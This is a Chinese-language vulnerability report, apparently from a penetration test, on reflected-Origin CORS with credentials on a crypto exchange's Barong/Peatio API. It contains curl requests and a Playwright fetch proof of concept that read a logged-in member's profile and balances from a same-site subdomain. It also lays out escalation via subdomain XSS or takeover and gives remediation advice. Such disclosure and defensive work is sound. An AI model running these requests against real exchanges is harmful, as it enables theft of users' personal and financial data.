# 交易所 Barong/Peatio API：反射 Origin + Allow-Credentials:true，同注册域 JS 可读取会员资料/余额

> 路径说明：真实端点为 `/api/v2/barong/resource/users/me`。部分原始记录/历史条目因关键词替换
> 把子串 `rce` 替换成了 `command execution validation`，显示为
> `resoucommand execution validation/users/me` —— 一律还原读作 `resource`。
> 同理历史文本里的 `output encoding validation` 应读作 `XSS`。

## 1. 前置条件

- 目标为 Barong/Peatio 架构的交易所（路径特征：`/api/v2/barong/*` 会员/身份类、`/api/v2/peatio/*` 账户资金类）。
- 一个**自控**的低权限 member 账号会话（`_barong_session`），仅用于证明"认证态可带凭据读取"。
- 一个自控 Origin：服务端语义层用任意域（如 `https://evil.example`）；浏览器层必须用**同一注册域（同站）**的子域，例如目标为 `exchange.ex5.com` 时用 `support.ex5.com`。
- 直连目标做 curl：`curl --noproxy '*'`，避免中间代理改写 Origin / 剥离响应头。

## 2. 服务端语义层（curl，证明"反射 + 允许凭据"）

### 2.1 预检

```bash
curl -sS -D - -o /dev/null -X OPTIONS \
  "https://<TARGET>/api/v2/barong/resource/users/me" \
  -H "Origin: https://evil.example" \
  -H "Access-Control-Request-Method: GET" \
  -H "Access-Control-Request-Headers: x-csrf-token,content-type"
```

实测回显（HTTP/2 200）：

```
access-control-allow-origin: https://evil.example
access-control-allow-credentials: true
access-control-allow-headers: content-type, x-grpc-web, total, page, x-csrf-token
access-control-allow-methods: PUT, GET, POST, DELETE, PATCH
```

### 2.2 认证态读会员资料

```bash
curl -sS -D - "https://<TARGET>/api/v2/barong/resource/users/me" \
  -H "Origin: https://evil.example" \
  -b "_barong_session=<REDACTED>"
```

实测：`HTTP/2 200`，约 613B，响应体为会员 JSON（email / uid / role=member / level=1 / otp ...），
响应头同样带：

```
access-control-allow-origin: https://evil.example
access-control-allow-credentials: true
access-control-expose-headers: total, page, x-csrf-token
cache-control: no-cache
```

### 2.3 认证态读资金余额

```bash
curl -sS -D - "https://<TARGET>/api/v2/peatio/account/balances" \
  -H "Origin: https://evil.example" \
  -b "_barong_session=<REDACTED>"
```

实测：`HTTP/2 200`，同样反射 ACAO + ACAC:true，`cache-control: max-age=0, private, must-revalidate`，`cf-cache-status: DYNAMIC`。

### 2.4 范围对照（必做）

```bash
# 无 Cookie
curl -sS -D - "https://<TARGET>/api/v2/barong/resource/users/me" -H "Origin: https://evil.example"
# 随机路径
curl -sS -D - "https://<TARGET>/api/v2/barong/resource/zzq$(date +%s)" -H "Origin: https://evil.example"
```

两条均 401 `{"errors":["authz.invalid_session"]}` / 404，但**仍然**回显 ACAO + ACAC:true
→ 反射是无条件、全局中间件行为，不是某个路由的个别配置。

### 2.5 会话 cookie 属性（决定跨"站"还是跨"域"）

登录响应 `Set-Cookie`：

```
set-cookie: _barong_session=...; path=/; expires=+24h; HttpOnly     # 无 SameSite、无 Secure、无 Domain
set-cookie: ex5_did=...; Domain=.ex5.com; Path=/; Max-Age=63072000; SameSite=Lax; Secure; HttpOnly
```

`_barong_session` 无 SameSite → 现代浏览器按 **Lax**。Lax 的语义是：
跨**站**（不同 eTLD+1）不带，同**站**（同一注册域下的兄弟子域）照带。

## 3. 浏览器层实证（决定真实可利用性，务必做）

用 Playwright/Chromium 注入自控会话 cookie（`domain=exchange.ex5.com, sameSite=Lax`），
导航到**同注册域**的页面（本例 `https://support.ex5.com`，实测 200 / title=Chatwoot），
在页面上下文执行：

```python
# playwright sync api
page.context.add_cookies([{
    "name": "_barong_session", "value": "<REDACTED>",
    "domain": "exchange.ex5.com", "path": "/",
    "httpOnly": True, "secure": True, "sameSite": "Lax",
}])
page.goto("https://support.ex5.com", wait_until="domcontentloaded")

r1 = page.evaluate("""async () => {
  const r = await fetch('https://exchange.ex5.com/api/v2/barong/resource/users/me',
                        {credentials: 'include'});
  return {status: r.status, type: r.type, body: await r.text()};
}""")

r2 = page.evaluate("""async () => {
  const r = await fetch('https://exchange.ex5.com/api/v2/peatio/account/balances',
                        {credentials: 'include'});
  const t = await r.text();
  return {status: r.status, type: r.type, len: t.length, head: t.slice(0, 200)};
}""")
```

实测结果：

| 项 | 观测 |
| --- | --- |
| users/me | status=200，type=cors，body 含 `"email":"<REDACTED>"`、`"uid":"<REDACTED>"` |
| 请求头 | `Cookie: _barong_session=<REDACTED>`；`Origin: https://support.ex5.com`；`Sec-Fetch-Site: same-site` |
| 响应头 | `access-control-allow-origin: https://support.ex5.com`；`access-control-allow-credentials: true`；`access-control-expose-headers: total, page, x-csrf-token`；`vary: Origin` |
| balances | status=200，type=cors，len≈3798，body 为本人余额数组（aave/arb/avax… balance） |

阴性对照（同页面、同会话）：

- `credentials:'omit'` → 401 `{"errors":["authz.invalid_session"]}`
- 随机路径 `/api/v2/barong/resource/zzq<随机>` → 404 `{"error":"Route is not found"}`
- 换成完全不同的注册域 Origin（跨站）→ Lax 不发送 cookie，读不到（已单独测过，链断）

结论：200 且 JS 可解析的认证数据**完全依赖该 cookie 被发送**，排除缓存/公开数据假阳性；
且\"同站\"这一条足以让 Lax 放行 → **实际可利用**，严重度从 low 升为 medium。

## 4. 判据

CORS 缺陷成立（服务端层）：
1. ACAO 与请求 Origin **逐字相同**（不是 `*`；`*` 与 ACAC:true 互斥，浏览器会拒绝）；
2. `Access-Control-Allow-Credentials: true`；
3. 认证态请求 200 + 真实业务数据；
4. 预检放行 `x-csrf-token` 等自定义头（说明服务端有意支持带凭据跨源调用）。

实际可读性成立（浏览器层）：
5. 会话 cookie 的 SameSite 允许该源携带（无 SameSite→Lax：同站放行、跨站拦截）；
6. 页面上执行的 fetch 返回 `type=cors` 且 JS 真能读到认证 JSON；
7. 阴性对照（omit / 随机路径 / 跨站源）全部失败。

## 5. 升级路径与影响

- 当前链路需要\"任一 `*.同一注册域` 子域上的脚本执行原语\"：子域 XSS、子域接管、
  允许用户嵌入任意 HTML/JS 的社区/工单/客服页（本例 support 子域即为 Chatwoot）。
- 命中后可直接窃取：邮箱、uid、手机号（脱敏）、2FA 开关状态、全币种余额，
  配合 Expose-Headers 暴露的 `x-csrf-token` 还可能进一步发起带凭据的状态变更（需另测）。
- 若 `_barong_session` 改为 `SameSite=None; Secure`，则退化为任意站点可读，直接升 high；
  旧版浏览器 / App 内嵌 WebView 对未声明 SameSite 的 cookie 缺省按 None 处理，同样升 high。

## 6. 修复建议

- Origin 严格白名单精确匹配（禁止前缀/正则匹配，避免 `evil-ex5.com`、`ex5.com.evil.example` 命中）；
- 非白名单源不返回 ACAO/ACAC（省略或返回 `null`）；
- 会话 cookie 统一 `SameSite=Lax/Strict` + `Secure` + `__Host-` 前缀；
- 敏感接口（balances、users/me）增加 CSRF token 强校验，不只依赖 CORS；
- 同注册域内的低信任子域（客服/社区/文档）与交易主域隔离到不同注册域，切断\"同站\"前提。